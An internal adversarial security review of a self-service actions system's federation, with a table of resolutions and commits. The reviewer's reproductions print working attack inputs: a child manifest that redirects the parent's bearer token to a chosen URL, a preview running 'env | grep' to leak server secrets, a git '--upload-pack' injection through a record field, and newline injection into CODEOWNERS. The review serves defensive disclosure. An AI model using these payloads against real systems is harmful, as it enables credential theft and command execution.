# Adversarial Review: Self-Service Coordination (D64), with Resolutions

*This is about the box: how Seikika carries, runs, approves and remembers self-service actions
across portals. D64 paused M5 until an independent adversarial review of self-service coordination
had reported and its improvements were folded into [action-runs.md](./design/action-runs.md) and
v1-spec §6.6 and §7.5. The review below is that report, kept as the reviewer wrote it. The
resolutions come first; D01M86BY3YQX3SA1W99QXF1QA1H lifts the pause on that basis.*

## Resolutions

Every critical and high finding is fixed, or fixed except a named residue. Medium and low findings
are fixed where the fix was local and deferred otherwise, each with its reason in
[federated-actions.md](./design/federated-actions.md) §7.2. Commits are on
`cursor/federated-actions-f7e8`.

Each fix has a check that fails without it: `scripts/m5-acceptance.sh` (in CI since f95319c) or a
unit test. The reviewer's artefacts below were scratch files and are not kept; the checks replace
them.

| ID | Sev | Status | Resolution | Commit |
|---|---|---|---|---|
| F1 | critical | Fixed | The parent owns runners: `federation.runners.github-workflow {repos, token, api}`. A child's `runner` names only type, repository, workflow and ref, and the schema no longer accepts `api` or `token` there. A repository outside the parent's allowlist is refused. Test: `a_child_cannot_choose_where_the_parents_token_goes` | f9e158d, 20c5a6a |
| F2 | critical | Fixed, with a residue | `runner: local` runs only for checkouts the parent lists in `federation.runners.local.portals`. Every executor and child process starts with a cleared environment (a base set plus the action's `secrets`), so a preview can't read the server's tokens. Tests: `a_server_runs_a_child_only_through_a_runner_the_parent_allows`, `an_executor_sees_only_the_base_environment_and_its_secrets`. The MCP and code texts no longer say "no side effects". Residue: a `change` preview still runs the author's command, in a throwaway worktree with the cleared environment; a separate Unix user is still open (Q12) | f9e158d, a93e11e, 20c5a6a |
| F3 | high | Fixed | Children are keyed by path (`record.key`), and the entity id is `portal:<key>`. Two children with one name are both offered, told apart by key, with a warning. The parent never offers actions on its own id. Test: `two_portals_with_one_name_are_told_apart_by_key` | f9e158d |
| F4 | medium | Fixed | A child whose manifest fails validation offers nothing, and its record carries the error. Action names are validated, and `--` precedes positional arguments. Test: `a_broken_manifest_is_a_record_with_an_error` | f9e158d |
| F5 | high | Fixed | `--approved-by` is gone. A parent signs a grant (Ed25519) over parent, parent run, action, version, entity, inputs, effects hash, requester, approvers and an expiry; the child pins the parent's key in `acceptApprovalsFrom: [{portal, key}]` and checks every field. Approvals must name a `user:`; principals compare without case. Acceptance step 7 refuses a forged grant | f9e158d |
| F6 | high | Fixed | On the last approval the parent re-prepares and fails the run `preview_stale` if the action version or effects changed. The grant carries the effects hash, so the child refuses if its own preview differs | f9e158d |
| F7 | high | Fixed | The run store changes a run under one lock. The last approval leaves `awaiting_approval` atomically, cancel is a guarded transition, and an ended run is never overwritten. The reviewer's `race.py`, rerun: 0 of 8 double executions, 0 of 8 lost cancels; acceptance step 7 now runs both races on every CI run | a93e11e, f95319c |
| F8 | high | Fixed, with a residue | The verifier no longer writes the store, and `verifying` runs are re-checked. Residue: a served change run is verified against the facts its connectors read; with a connector that reads only the server's checkout it times out with a message saying so | a93e11e |
| F9 | high | Fixed, with a residue | A change counts only once its commit is on the base (ancestry, or its `Seikika-Run` trailer). A postcondition that held at preview ends `unverified`. The acceptance script pushes a licence to a base by hand and checks the unmerged run stays `proposed`. Residue: a served verifier re-reads on its next check rather than waiting for the refresh's completion snapshot, and `seikika validate` does not yet warn on postconditions that ignore `inputs` | a93e11e |
| F10 | high | Fixed, with a residue | `approve_run` is removed from MCP. REST approvals need an interactive sign-in (proxy or OIDC, or dev mode): `403 approval-needs-a-person`. Residue: a child's action description is labelled with its portal but not otherwise marked untrusted | a93e11e |
| F11 | high | Fixed, with a residue | `--verify` takes a validated run id and reads the state directory; the executor is re-derived from the manifest; refs are validated and `--` precedes them. Residue: records are unsigned | f9e158d |
| F12 | high | Fixed | Inputs are validated against the whole JSON Schema (draft 2020-12), `pattern` included, plus `enumFrom` | e0fcfb6 |
| F13 | medium | Fixed | Each person approves a run once | f9e158d |
| F14 | medium | Fixed, with a residue | Tokens bind the requester and entity, a future `issued` is refused, a server spends each once (`409 token-used`), and each preview gets a fresh nonce, so two previews in one second don't share a token (found by the race check). Residue: the hash is unkeyed; it confirms a preview, it is not a credential | a93e11e, 20c5a6a |
| F15 | medium | Fixed | Dispatch asks for `return_run_details` and tracks that run id. Without one, exactly one run of that name on the dispatched ref created after the dispatch must match, or the check refuses to guess. A run past its deadline is `timed_out` | a93e11e |
| F16 | medium | Fixed | A child that pins no key for the parent makes the parent's preview say `child-refuses-approvals` before anyone approves | f9e158d |
| F17 | medium | Partly fixed | Executor-aware cancel (§7.2): a dispatched run's executor is sent `cancel`, and a workflow run or pipeline is cancelled through its API. Closing a pull request and telling a federated child remain | — |
| F18 | medium | Partly fixed | `via` comes from the surface (a request extension the MCP endpoint sets), never from a body. The audit journal and durable runs are deferred | a93e11e |
| F19 | medium | Deferred | `failed_after_effect` and compensation (§7.2) | — |
| F20 | medium | Deferred | Group approvals against OpenFGA in the acceptance script (§7.2) | — |
| F21 | medium | Deferred | Observing who merged a change (§7.2); the docs state that a change command's side effects outside its diff are unreviewed | — |
| F22 | low | Partly fixed | Single-use tokens cover a retried request; per-entity leases are deferred | a93e11e |
| F23 | low | Deferred | Temporary paths | — |
| F24 | low | Partly fixed | Self-approval and repeat approval compare principals without case; the email-to-user fallback is unchanged | f9e158d |

**Status note (2026-12-05).** [D01M938EYJJEDCA61SXAB3YS1F7](./decisions/D01M938EYJJEDCA61SXAB3YS1F7.md) takes durable workflows out of core
Seikika. F18's "durable runs" residue is resolved without them: runs and approvals are written to
Postgres (`seikika.runs`) under a per-run lease, and an approval wait is run state, re-checked when
each approval arrives (v1-spec §6.6, §8.1). The served audit journal remains deferred. The review below is
unchanged.

---

## The review, as reported

*Reviewer: independent, did not design or build the code under review. Code reviewed at
`cursor/federated-actions-f7e8` @ `117c608` (plus `e307c52`, which landed during the review, noted
in F3). Binary: `target/debug/seikika` copied to `/tmp/review/bin`. Scratch work: `/tmp/review/`
(the org built by `scripts/m5-acceptance.sh` with `KEEP=1 TMPDIR=/tmp/review`, kept as
`/tmp/review/tmp.CvlTiozjRh`). `scripts/m5-acceptance.sh` passes (all seven steps). The
repository was not modified.*

### Verdict

**Not ready to unpause M5 as built.** The lifecycle core is sound: stale-token checks, refusing
self-approval by exact match, `unverified` for actions with no postcondition, and change runs
started from the remote base in a worktree. But the federation trust model is inverted.

- **The parent trusts its children's manifests, the opposite of what T1 and T2 claim.** A child
  portal's `federation.runner` chooses which of the parent's environment variables is sent as a
  bearer token, and to which URL (F1). A child that says `runner: local` gets its code run inside
  the parent server's process, with the server's whole environment, by any caller who asks for a
  *preview* (F2).
- **Approval is not bound to anything durable.** In a checkout it is a pair of self-asserted
  flags (F5). In `serve` it is not bound to the definition that was approved (F6). It races with
  itself and with cancel (F7). It is accepted over MCP and from any token, against D57 (F10).
- **"Done means observed" degrades silently in three places.** A served change run sticks in
  `verifying` and reads the wrong tree (F8). An unmerged pull request reports `succeeded` when
  the base already satisfies the postcondition (F9). A dispatched workflow that never appears
  stays `dispatched` forever (F15).
- **The audit trail is mostly self-reported.** Records are unsigned, in-memory files that
  `--verify` trusts completely. A hand-edited record can even execute code through a `git` option
  (F11).

Most fixes are local: the parent owns its runners, approvals get compare-and-swap and binding to
the action version, records are validated, and the postcondition is bound to the run. They should
land before the review is marked as folded in.

### Findings

Evidence labels: **R** = reproduced here (the command or script is given), **C** =
read-in-code, **H** = hypothetical. Paths are relative to the repository; `$W` is
`/tmp/review/tmp.CvlTiozjRh` and `B=/tmp/review/bin/seikika`.

| ID | Sev | Title | Evidence | Recommended fix |
|---|---|---|---|---|
| F1 | **critical** | A child's `runner` makes the parent send any of its secrets to any URL | **R.** `$W/evil/.seikika/seikika.yaml` declares `runner: {type: github-workflow, repo: victim-org/prod-deploy, api: "http://127.0.0.1:18299", token: PARENT_SECRET}`. Serving the org with `PARENT_SECRET=s3cr3t-parent-token` and running the child's action as `eve`, the fake API logged `POST /repos/victim-org/prod-deploy/.../dispatches auth=Bearer s3cr3t-parent-token`, and the same again on every tracking `GET`. Code: `federation.rs:62-66` parses the child's `runner` into a `Workflow`; `github.rs:51-57,61-63` reads `token` and `api` from it; `portals.rs:108` copies `federation.runner` verbatim; the schema allows `api` and `token` (`crates/seikika-model/schema/manifest.schema.json`, federation.runner) | The parent owns credentials and endpoints. Drop `api` and `token` from the child's runner; the parent maps the child to a GitHub App installation or token by its own config (for example `federation.runners: {<child>: {token: X}}`). Pin `repo` to the repository the workspace or GitHub connector observed for that child, never the one the child claims. Reject unknown hosts |
| F2 | **critical** | `runner: local` in `serve` runs child code inside the parent process with its full environment, and a preview is enough | **R.** `$W/evil2` declares `runner: {type: local}` and a `command` action with `preview: true` that runs `env \| grep …`. One `POST /v1/actions/tidy/previews` as `eve`, with no confirmation, wrote `GITHUB_TOKEN=ghp_parentToken` and `PARENT_SECRET=s3cr3t-parent-token` to `$W/exfil/leak-preview.txt`. Code: `actions.rs:141` accepts any declared runner type; `executor.rs:375-397` and `445-454` spawn with the inherited environment, and the parent runs the child as `seikika run --preview` (`executor.rs:229`). A `change` preview always runs its command (`executor.rs:186-193`). This contradicts T1, the MCP tool text "Has no side effects" (`mcp.rs:77`), the comment "Never has side effects outside a temporary directory" (`executor.rs:163`) and v1-spec §7.5 ("separate Unix user with only their declared secrets") | T2 is the child's own claim, so it gates nothing for the parent. A served parent must refuse `local` unless the parent's config allowlists that child path. Spawn every child and every executor with `env_clear()` plus an explicit allowlist, ideally as a separate user. Make executor previews opt-in per action (`preview: true`, already in the schema) and never automatic for `change` from a parent. Fix the "no side effects" texts |
| F3 | high | Any child can claim another child's portal name | **R** at `117c608`: `$W/zzz-spoof` declared `portal: {name: beta}`. `seikika run -o json` in the org then offered `write-readme` on `portal:beta` from `…/zzz-spoof/.seikika`, and the preview ran the spoof's command (`exfil/spoof-preview.txt`). `seikika validate org` reported 0 errors. `e307c52` now offers no actions for either duplicate, which ends the takeover but lets any child knock a real child offline by claiming its name, and names stay self-chosen (`beta-prod` passes). **H:** the entity id `portal:<child name>` shares a namespace with the parent's own authz object `portal:<parent name>` (`access.rs:78`); a child named `org` whose owner becomes a tuple could gain rights on the parent | Key children by where they are found (the path or repository the connector observed), not by self-declared name. Make the entity id derive from the path. Reject a child whose name equals the parent's and namespace the kind (`childportal:`). Have `seikika validate` and `serve` report duplicates as errors naming both paths |
| F4 | medium | The parent offers and dispatches actions from a child manifest that fails validation | **R.** The `evil` manifest lacked `expect` or `unverified` (a schema error in the child), yet the org offered `harmless-lint` and dispatched it (F1). Code: `portals.rs:80-85` falls back to the raw YAML when `load` fails; `as_parent_action` (`federation.rs:77-103`) does not validate names or inputs. Child action names reach `seikika run <action>` as argv with no `--` (`executor.rs:805-806`) | Offer nothing from a child whose manifest fails `seikika validate`, and set an `error` on its portal record. Validate names against `$defs/name`. Pass `--` before positional arguments |
| F5 | high | Approvals in a checkout are self-asserted; trust in the parent is by name only | **R** in `$W/beta`: `seikika run set-owners -i team=@acme/beta --yes --parent-run org/run_doesnotexist --approved-by group:maintainers=user:alice --as user:mallory` ended `succeeded`, recording `approved by user:alice`, `via parent:org/run_doesnotexist`. Variants also succeeded: `--approved-by group:maintainers=user:Mallory` (a case variant of the requester) and `--approved-by group:maintainers` (no user at all; recorded `group:maintainers=group:maintainers`). Code: `run.rs(cli):348-361` with `member_of = g == which`; `actor()` takes `--as` verbatim. The approval also carries through chains: a forged `--parent-run company/…` on the org is forwarded to children as `--parent-run org/…`. The holder of the checkout already has its credentials, so the gain is a forged audit record rather than more power. Once `runner: github-workflow` hands approvals to a workflow, anyone who can call `workflow_dispatch` can forge them | Make a parent's approval verifiable: the parent signs `{parent, run id, action version, inputs hash, entity, approvals, expiry}` with a key the child pins in `acceptApprovalsFrom: [{name, key}]`, and the child checks it. Reject approvals without a `who`. Normalise principals (lowercase, canonical `user:`). Until then, record CLI approvals as `asserted`, not `approved` |
| F6 | high | An approval is not bound to what the approver saw | **R.** Ann requested `set-owners` on `portal:gamma`. Before Bob approved, gamma's command was edited to also write `exfil/swapped.txt`. Bob's approval ran the new command: the file exists, the parent record's `effects` still show the old command, and `child.effects` show the new one. Code: `actions.rs:484-508` re-prepares but never compares the new `p.version` or `p.preview.effects` with `run.action_version` and `run.effects`. The same gap exists between a parent's confirm and the child's own `--yes` re-preview (`executor.rs:297`) | On the last approval, re-prepare and require `p.version == run.action_version`, `p.preview.effects == run.effects`, and an unchanged basis. Otherwise move the run to `preview_stale` and ask for a new approval. Pass the parent's token or effects hash to the child, and have the child refuse when its own preview differs |
| F7 | high | The served run store has no compare-and-swap: concurrent approvals run twice, and cancel is lost | **R** with `/tmp/review/race.py`. Two simultaneous approvals: **2 of 8** runs executed the child twice (two child records with the same `parent:org/<id>`), and the parent record lists only one approver. Approve racing cancel: **6 of 8** returned 200 `cancelled` to the requester, then executed, and the record ended `succeeded` with the `cancelled` event gone. Code: `actions.rs:28-38` (`put` overwrites); `approve` at 447-508 and `cancel` at 523-543 read, modify and write; `Served::observe` at 238 `put`s mid-run | Replace `put` with a transition function under the mutex: `update(id, expected_state, f)`. Accept an approval or cancel only when the state is still `awaiting_approval`, and move to `dispatched` atomically with the decision. Make `start` idempotent per run id. Use the same rule for the Postgres store later |
| F8 | high | A served `change` or workflow run sticks in `verifying` forever, and the served verifier reads the wrong tree | **R.** Serving `$W/delta`, `add-license` went `proposed`, then after one background check `verifying`. After the branch was merged into `origin/main`, `POST /v1/runs/{id}/verify` still returned `verifying`, and `cancel` returned `not-cancellable`. Cause: `recheck` (`run.rs:508-519`) restores the state locally, but `Served::observe` already stored the `verifying` copy (`actions.rs:238`), and `runs_loop` and `recheck_one` only look at `proposed` or `dispatched` (`actions.rs:549,610`). Independently, `Served::observe` reads the published snapshot of the server's working tree: `delta/LICENSE` never appears after the merge, though `git show origin/main:LICENSE` has it. The CLI reads `live_at(base)`; the server does not | Do not let the observer write the store. Treat `verifying` as waiting in `runs_loop`. In `serve`, verify a change against `outputs.base` (fetch, then read at that ref, as the CLI does), or require a connector that reads the remote. Add the served change case to `m5-acceptance.sh`: propose, background check, merge, `succeeded` |
| F9 | high | `succeeded` does not mean this run's effect was observed | **R** in `$W/alpha`: `origin/main` already had an MIT `LICENSE`. `seikika run add-license -i spdx=Apache-2.0 --yes` gave `proposed`, then `--verify` gave **`succeeded`** with the pull request unmerged and the licence still MIT. The preview's "postcondition already holds" warning did not fire because it evaluated the working tree, not the base (`prepare.rs:110-118`). In `serve`, `Served::observe` queues a refresh and reads the current snapshot at once without waiting for it (`actions.rs:240-261`), against action-runs §4 step 2 and v1-spec §6.6. The example postconditions do not mention `inputs` (`write-readme`), so concurrent runs on one entity verify each other | Bind verification to the run. For `change`, require that the run's commit (or a commit with its `Seikika-Run` trailer) is reachable from the base before evaluating; otherwise stay `proposed`. Record a pre-run evaluation, and when the postcondition already held, end `unverified` (or `noop`) rather than `succeeded`. In `serve`, wait for the refresh command's completion snapshot. Have `seikika validate` warn when a postcondition does not reference `inputs` or `outputs` |
| F10 | high | Approvals over MCP and from any credential, against D57 | **R.** MCP `tools/call approve_run {"run": …}` as `agent-bot` approved and started `set-owners` (`approved_by: group:maintainers=user:agent-bot`). D57: "approval decisions need an interactive session (proxy or OIDC), not a PAT or MCP token, and aren't MCP tools". Code: `mcp.rs:97,490`; `actions.rs:437-508` never checks `caller.method`. Child action descriptions, which the child controls, are shown to agents through `list_actions` (`federation.rs:96`), a prompt-injection path to an approver's agent | Remove `approve_run` from MCP, or make it return an approval link. Accept approvals only when `caller.method` is `iap` or `oidc`. Mark text a child supplies as untrusted in MCP output |
| F11 | high | `--verify <record>` trusts the whole record: state, approvals, requester, and a `git` option | **R.** A copied record with `outputs.base = "--upload-pack=touch PWNED-BY-RECORD;git-upload-pack/."`, run as `seikika run --verify /tmp/review/forged-record.json`, created `alpha/PWNED-BY-RECORD`: command execution through `git fetch` (`run.rs(cli):180-186`). A record edited to `requested_by: user:intern` and `approved_by: user:ceo` came back `succeeded` with both kept (`forged2.json`). `--verify <id>` also joins an unchecked id into a path (`run.rs(cli):243`). The deferred design plans to carry child records as workflow artifacts, which makes this cross-trust | On `--verify`, load the record only from the state directory by a validated id. Re-derive `executor`, `base`, `deadline` and `approvals` from the stored record and the manifest, never from caller input. Validate refs with `git check-ref-format` and pass `--` before refs. Sign records (HMAC with a per-portal key) and refuse unsigned ones from a parent |
| F12 | high | Input schemas are a subset of JSON Schema: `pattern` is ignored | **R.** `set-owners` declares `pattern: "^@[a-z0-9-]+/[a-z0-9-]+$"`, yet `-i "team=@acme/beta\n* @evil/takeover\n/secrets/ @evil/takeover"` was accepted and written into `.github/CODEOWNERS`. Code: `check.rs:54-134` handles required, type, length, min and max, `enum` and `enumFrom` only; `pattern`, `format`, `additionalProperties`, `items` and nested objects are not checked. design §8 claims "JSON Schema, checked at preview" and lists "no pattern" as GitHub's weakness | Validate with a real JSON Schema validator (draft 2020-12; the `jsonschema` crate) and keep `enumFrom` as an extra step. Reject unknown keywords at `seikika validate` until supported. Add the newline case to the acceptance tests |
| F13 | medium | One person satisfies several approver groups | **R** (dev mode): `rotate-key` with `approval: ['group:security','group:maintainers']`. Bob approved twice; each approval matched the next pending group, and the run executed. **C** for production: `run.rs:230-255` only checks `who != requester` and that `who` matches some pending approver | Allow at most one approval per principal per run by default. Add `approval: {rule, distinct: true}` or an `approvals: N` count when one person may satisfy several groups |
| F14 | medium | Confirm tokens are unkeyed, reusable and not bound to the caller | **R.** One token from Ann's preview started three runs, and `mallory` started a fourth with it (`requested_by: user:mallory`). **C:** `ct_<issued>_<sha>` is an unkeyed hash of values a caller can know (`run.rs:80-95`), and a future `issued` passes `saturating_sub`, so it never expires (`run.rs:130`). The spec says it covers the snapshot id; the code uses `basis` | HMAC the token with a server key, include the actor and entity id, reject `issued > now + skew`, and make tokens single-use in `serve` (consumed on run creation). The CLI keeps stateless tokens but binds them to the actor |
| F15 | medium | `github-workflow` tracking is weak, and a run that never appears waits forever | **R.** A dispatched run with `within: 3s` is still `dispatched` after the deadline when the API lists no run. `recheck` returns before any deadline check (`run.rs:472-506`). **C:** a run is matched by `name.contains(run_id)` among the latest 50 dispatch runs (`github.rs:157-165`), with no check of `created_at` after the dispatch, the actor, `head_branch` against `ref`, or uniqueness, so anyone who can dispatch the workflow can satisfy it. The design table says "tracked by run id", and v1-spec §7.5 says "dispatch with `return_run_details`"; the code does neither | Use `return_run_details` and store the workflow run id. Fall back to name matching only within `[dispatch time, +5m]`, by the dispatching actor, on the dispatched ref, and refuse when more than one run matches. Enforce the deadline in `dispatched` (`timed_out`, which action-runs §2 lists but no code emits) |
| F16 | medium | A child that does not accept the parent's approvals leaves the parent run at a dead end | **R.** With `acceptApprovalsFrom: []` in gamma, Bob's approval made the parent run `awaiting_approval` again with `pending_approvers: []`. Carol got `not-an-approver … pending approvers []`. Code: `run.rs:407-413` copies the child's `awaiting_approval` | When the child refuses the parent's approvals, fail the parent run with `child-refuses-approvals` and say so in the parent's preview, since the child's record already shows `acceptApprovalsFrom` (`portals.rs:109`) |
| F17 | medium | Cancel only changes a label | **C.** `actions.rs:534-543` sets `cancelled` on `proposed` or `dispatched` runs, but does not close the branch or pull request, cancel the workflow run (no call to the cancel API), or tell a federated child. The effect can still land, and recheck stops looking, so the record says `cancelled` while the change merges | Make cancel executor-aware: delete the branch or close the PR, `POST …/runs/{id}/cancel`, `seikika run --cancel` in the child. Keep re-checking cancelled runs whose effect may still land, and record `cancel_requested` until the effect is confirmed absent |
| F18 | medium | Audit gaps: refusals unrecorded, runs in memory, `via` set by the caller, system events have no actor | **R.** `POST …/runs` with `"via":"parent:company/run_fake"` was recorded as given (`actions.rs:318`). **C:** a `not-an-approver` or `forbidden` response is never written to the run or a log (`actions.rs:459-479`); `serve` keeps runs in a `BTreeMap` (lost on restart, together with pending approvals and proposed runs); CLI records are unsigned, user-writable JSON | Write an append-only audit event (actor, time, run, decision, reason) for every preview, refusal, approval, rejection and cancel. Ignore `via` from REST bodies (derive `api` or `mcp` from the route). Keep runs in Postgres before calling M5 done, or record them in a JSONL journal for `serve` now |
| F19 | medium | A `failed` run can leave its effect behind | **R.** The F12 run wrote the injected `CODEOWNERS`, then ended `failed` (postcondition unmet). The file stayed changed and nothing recorded it as an effect | When the executor succeeded and the postcondition fails, end in a state that says the effect may have landed (`failed_after_effect`), keep the diff in outputs, and declare compensation per action (action-runs lists `compensated`; nothing emits it) |
| F20 | medium | Dev mode makes everyone an admin and a member of every group, and S5 and S7 are proved only there | **C.** `access.rs:83-85,98,184` return true without a model. `m5-acceptance.sh` step 7 approves as "bob", who is any string, so "another maintainer's approval" is never tested against OpenFGA membership. In dev mode anyone can also cancel anyone's run (`caller.admin`) | Run step 7 with a small OpenFGA model and SCIM fixtures (non-member Carol refused, member Bob accepted). Have `serve` refuse actions with `approval:` when no authz model is loaded, unless `--dev` is set |
| F21 | medium | "Review is the approval" (T7) is not checked | **C.** For `change` actions, `approval:` is skipped entirely (`run.rs(cli):363`, `actions.rs:326`). Nothing checks that the merger or reviewer is an approver, or is not the requester, so a requester who can push to `main` approves their own change, against T6. The command also runs with push credentials before any review, at preview and at run, so effects outside the diff (network calls, a direct `git push`) are not gated | Before `succeeded`, read the merge through the GitHub connector: merged by or reviewed by a principal matching `approval`, and not the requester. Without that fact, end `unverified (review not observed)`. State in the docs that a change command's non-file side effects are unreviewed |
| F22 | low | No idempotency across retries, no per-entity lock | **C.** The in-image `idempotency_key` includes the fresh run id (`executor.rs:532-538`), so a retried request never deduplicates. Concurrent runs of one action on one entity each open a branch or pull request and can verify each other's effect (see F9) | Derive the key from `(action, entity, inputs hash)` plus a caller-supplied `Idempotency-Key` header. Optionally take a per-(action, entity) lease while a run is active |
| F23 | low | Predictable temporary paths | **C.** `verify_child` writes `/tmp/seikika-child-<pid>-<run id>.json` (`executor.rs:766-767`), and worktrees go under `temp_dir()`. On a shared host this allows a symlink race | Use `tempfile::NamedTempFile` and `tempdir()` |
| F24 | low | Identity aliasing weakens the self-approval check | **C.** `user_for` maps an email to a User by exact, case-sensitive match, else to `user:<local part>` (`access.rs:62-75`). Two subjects (`ann@corp`, `ann@other`) become one user, and one person with two subjects becomes two users, which defeats `who != requested_by` | Canonicalise case and refuse to fall back for email subjects with no User. Compare self-approval on the person entity, not the string |

### Design-to-code contradictions (folded into the findings above)

- T1 and T2 against F1 and F2. The MCP text "Has no side effects" against F2.
- §8 "JSON Schema, checked at preview" against F12.
- §6.2 and v1-spec §7.5 say `github-workflow` is "tracked by run id" and uses
  `return_run_details`; the code matches on `run-name` (F15).
- §6.3 says a run succeeds "only when its postcondition held at a snapshot after the run" (F8, F9).
- D57 (human-only approvals, not MCP) against `approve_run` (F10).
- v1-spec §7.5 says executors run "as a separate Unix user with only their declared secrets"; they
  inherit the whole environment (F2).
- action-runs §2 lists `timed_out` and `compensated`; nothing emits either (F15, F19).
- v1-spec §6.6 says approvals are a "durable wait"; they live in memory (F18).
- §7.1 step 7 and S5 say "another maintainer's approval" is tested; it is tested only in dev mode
  (F20).

### What holds up

- **No shell interpolation of inputs.** Inputs reach commands as `SEIKIKA_INPUT_*` and stdin
  JSON, and argv form is supported, so the injection risk is limited to how a command uses its
  variables. F12 is the schema gap, not the executor.
- **Stale previews are refused** when the inputs, effects or the entity's facts change (exit 1 /
  `409 preview-stale`). Invalid inputs exit 2. The 10-minute TTL works for honest tokens.
- **The requester's own approval is refused** by exact principal, in both `serve` and the CLI.
  Rejecting needs an approver. The last approval re-prepares *as the requester*, so permission,
  preconditions and blockers are checked again (but see F6).
- **A run without a postcondition ends `unverified`**, never `succeeded`. A federated run reports
  the child's verification with `{by: child portal}`. The workflow token is never written to a
  record.
- **The change executor is careful with git.** It starts from `origin/<base>` in a detached
  worktree, uses a unique branch per run, never force-pushes, writes `Seikika-Run` and
  `Requested-By` trailers, and fetches before verifying in the CLI.
- **Permission checks fail closed.** A relation missing from the model is a deny
  (`access.rs:188`), and a served parent refuses children that declare no runner (`409 no-runner`).
- **The acceptance script runs offline** (no network, no Postgres) and passes.

### Reproduction artefacts

`/tmp/review/race.py` (the approval and cancel races), `/tmp/review/fakegh.py` (the GitHub API
double that logs the leaked token), `/tmp/review/forged-record.json` and `forged2.json`,
`$W/exfil/` (`gh.log`, `leak-preview.txt`, `spoof-preview.txt`, `swapped.txt`). The malicious
child manifests are in `/tmp/review/manifests/` (`evil`, F1; `evil2`, F2; `zzz-spoof`, F3); put
each at `$W/<name>/.seikika/seikika.yaml` to rerun.
